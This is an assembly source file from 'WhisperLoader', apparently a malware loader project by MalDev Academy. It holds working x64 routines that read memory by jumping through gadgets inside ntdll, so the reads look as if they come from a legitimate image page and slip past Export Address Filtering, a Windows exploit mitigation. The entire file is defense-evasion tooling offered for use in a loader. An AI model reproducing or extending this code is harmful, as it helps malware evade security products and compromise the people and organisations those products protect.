# Copyright 2026 MalDev Academy
# WhisperLoader - Licensed under the Apache License, Version 2.0 (the "License")
# https://github.com/Maldev-Academy/WhisperLoader
#
# GNU-as version of ReadGadgets.asm (MASM): reads through ntdll's own 'mov rax,[rax]; ret' style gadgets so
# the access comes from an image page (EAF-clean). Without a gadget installed it falls back to a direct read.
# Assembled by the mingw-w64 cross build (Makefile).

    .intel_syntax noprefix

    .data
g_qGadgetQwordAddress:    .quad   0
g_qGadgetDwordAddress:    .quad   0
g_qGadgetWordAddress:     .quad   0

    .text

# VOID SetGadget(ULONG_PTR q, ULONG_PTR d, ULONG_PTR w)   -> rcx, rdx, r8
    .globl  SetGadget
    .func   SetGadget
SetGadget:
    mov     QWORD PTR [rip + g_qGadgetQwordAddress], rcx
    mov     QWORD PTR [rip + g_qGadgetDwordAddress], rdx
    mov     QWORD PTR [rip + g_qGadgetWordAddress], r8
    ret
    .endfunc

# ULONG_PTR ReadQwordViaGadget(ULONG_PTR p)
    .globl  ReadQwordViaGadget
    .func   ReadQwordViaGadget
ReadQwordViaGadget:
    mov     rdx, QWORD PTR [rip + g_qGadgetQwordAddress]
    test    rdx, rdx
    jz      1f
    mov     rax, rcx
    jmp     rdx
1:
    mov     rax, QWORD PTR [rcx]
    ret
    .endfunc

# ULONG_PTR ReadDwordViaGadget(ULONG_PTR p)
    .globl  ReadDwordViaGadget
    .func   ReadDwordViaGadget
ReadDwordViaGadget:
    mov     rdx, QWORD PTR [rip + g_qGadgetDwordAddress]
    test    rdx, rdx
    jz      1f
    mov     rax, rcx
    jmp     rdx
1:
    jmp     ReadQwordViaGadget
    .endfunc

# ULONG_PTR ReadWordViaGadget(ULONG_PTR p)
    .globl  ReadWordViaGadget
    .func   ReadWordViaGadget
ReadWordViaGadget:
    mov     rdx, QWORD PTR [rip + g_qGadgetWordAddress]
    test    rdx, rdx
    jz      1f
    mov     rax, rcx
    jmp     rdx
1:
    jmp     ReadDwordViaGadget
    .endfunc

/* ELF hosts only: the note marks the object as non-exec-stack */
#ifdef __ELF__
    .section .note.GNU-stack,"",@progbits
#endif
